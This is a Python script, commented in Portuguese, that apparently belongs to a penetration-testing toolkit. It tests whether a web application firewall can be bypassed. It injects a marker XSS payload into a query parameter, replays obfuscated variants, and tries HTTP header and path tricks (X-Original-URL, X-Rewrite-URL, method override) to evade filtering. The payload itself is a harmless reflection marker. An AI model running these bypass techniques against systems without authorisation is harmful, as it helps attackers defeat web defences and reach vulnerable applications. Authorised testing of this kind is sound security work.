#!/usr/bin/env python3
"""waf_bypass_probe.py — prova de bypass de WAF/filtro por replay de variantes.

Detectar o WAF (wafw00f) mede a defesa; este probe mede ATÉ ONDE ela segura:
1. Baseline: um payload de teste inofensivo (reflexão marcada, sem efeito) em
   um parâmetro de query → se o alvo responde 200 normal, não há o que bypassar
   (o resultado "sem WAF" também é medida de exposição e sai no summary).
2. Se bloqueado (403/406/WAF signature no corpo), replaya a mesma semente com
   variantes de transformação (payload_variants) + truques de camada HTTP
   (headers X-Original-URL/X-Rewrite-URL, method override, obfuscação de path).
3. BYPASS = a variante passa com status "normal" (200/3xx/5xx de app) onde o
   baseline foi barrado. Nada destrutivo: o payload é um marcador de reflexão.

Saída JSON:
{"blocked": true, "waf_signatures": [...], "bypasses": [{"technique", "kind",
"status", "excerpt"}], "baseline_status": 403}

argv[1] URL     endpoint com parâmetro (ex.: http://alvo/search?q=1)
argv[2] PARAM   opcional — nome do parâmetro a injetar (default: 1º da query ou "q")
argv[3] HEADER  opcional "Key: Value" csv (auth do grafo)
"""
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

sys.path.insert(0, "/app/profiles")
try:
    from payload_variants import variants
except Exception:  # noqa: BLE001 — fallback local (dev fora do container)
    sys.path.insert(0, ".")
    from payload_variants import variants  # type: ignore[no-redef]

URL = sys.argv[1] if len(sys.argv) > 1 else ""
PARAM = sys.argv[2] if len(sys.argv) > 2 and sys.argv[2] else ""
RAW_HEADERS = sys.argv[3] if len(sys.argv) > 3 else ""
BASE_HEADERS = {}
for pair in (RAW_HEADERS.split(",") if RAW_HEADERS else []):
    if ":" in pair:
        k, v = pair.split(":", 1)
        BASE_HEADERS[k.strip()] = v.strip()

TIMEOUT = 10
# Marcador inofensivo: se reflete, a rota executa; se é barrado, há filtro.
SEED = "<script>alert(9337)</script>"
MARKER = "9337"

_WAF_BODY = re.compile(
    r"(cloudflare|akamai|imperva|incapsula|mod_security|modsecurity|sucuri|"
    r"aws waf|barracuda|fortiweb|web application firewall|denied by|"
    r"request blocked|access denied|blocked by|not acceptable|challenge-platform)",
    re.I,
)
_BLOCK_STATUS = {403, 406, 419, 429, 501}
_MAX_VARIANT_REPLAYS = 16


def _request(url: str, extra_headers: dict | None = None, method: str = "GET") -> tuple[int, str]:
    headers = dict(BASE_HEADERS)
    headers.update(extra_headers or {})
    req = urllib.request.Request(url, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as resp:
            return resp.status, resp.read(100_000).decode("utf-8", errors="replace")
    except urllib.error.HTTPError as exc:
        try:
            return exc.code, exc.read(100_000).decode("utf-8", errors="replace")
        except Exception:  # noqa: BLE001
            return exc.code, ""
    except Exception as exc:  # noqa: BLE001
        return 0, f"probe_error: {type(exc).__name__}"


def _inject(url: str, param: str, value: str) -> str:
    parsed = urllib.parse.urlparse(url)
    query = dict(urllib.parse.parse_qsl(parsed.query))
    query[param] = value
    return urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(query)))


def _is_block(status: int, body: str) -> tuple[bool, list[str]]:
    signatures = sorted({m.group(0).lower() for m in _WAF_BODY.finditer(body or "")})[:4]
    return (status in _BLOCK_STATUS or bool(signatures)), signatures


def _is_pass(status: int) -> bool:
    return status not in _BLOCK_STATUS and status != 0


def main() -> None:
    if not URL:
        print(json.dumps({"error": "no_target"}))
        return
    parsed = urllib.parse.urlparse(URL)
    param = PARAM or (list(dict(urllib.parse.parse_qsl(parsed.query)).keys()) or ["q"])[0]

    baseline_url = _inject(URL, param, SEED)
    base_status, base_body = _request(baseline_url)
    blocked, waf_signatures = _is_block(base_status, base_body)

    result: dict = {
        "param": param,
        "seed": SEED,
        "baseline_status": base_status,
        "blocked": blocked,
        "waf_signatures": waf_signatures,
        "bypasses": [],
    }
    if not blocked:
        result["note"] = "rota executa o payload de teste sem filtro — não há WAF/filtro para bypassar (exposição medida)"
        print(json.dumps(result))
        return

    bypasses: list[dict] = []
    # 1) variantes de transformação do payload (attack-variants)
    for variant in variants(SEED, "waf_bypass", limit=_MAX_VARIANT_REPLAYS):
        status, body = _request(_inject(URL, param, variant["payload"]))
        if _is_pass(status):
            bypasses.append({
                "technique": variant["technique"],
                "kind": "payload_variant",
                "payload": variant["payload"][:160],
                "status": status,
                "excerpt": (body or "")[:200],
            })
            break  # um bypass provado basta para a prova — o resto é enumeração

    # 2) truques de camada HTTP (não-payload): header override, method override,
    #    obfuscação de path — o WAF barra o payload, a app nunca vê o filtro.
    http_tricks: list[tuple[str, str, dict, str]] = [
        ("x_original_url", baseline_url, {"X-Original-URL": urllib.parse.urlparse(baseline_url).path}, "GET"),
        ("x_rewrite_url", URL.split("?", 1)[0], {"X-Rewrite-URL": urllib.parse.urlparse(baseline_url).path}, "GET"),
        ("method_override_post", baseline_url, {"X-HTTP-Method-Override": "GET"}, "POST"),
        ("path_obfuscation", _inject(URL.replace("://", "://", 1), param, SEED).replace("/", "/./", 1), {}, "GET"),
    ]
    for technique, url, headers, method in http_tricks:
        status, body = _request(url, extra_headers=headers, method=method)
        if _is_pass(status):
            bypasses.append({
                "technique": technique,
                "kind": "http_layer",
                "status": status,
                "excerpt": (body or "")[:200],
            })

    result["bypasses"] = bypasses
    result["bypassed"] = bool(bypasses)
    print(json.dumps(result))


if __name__ == "__main__":
    main()
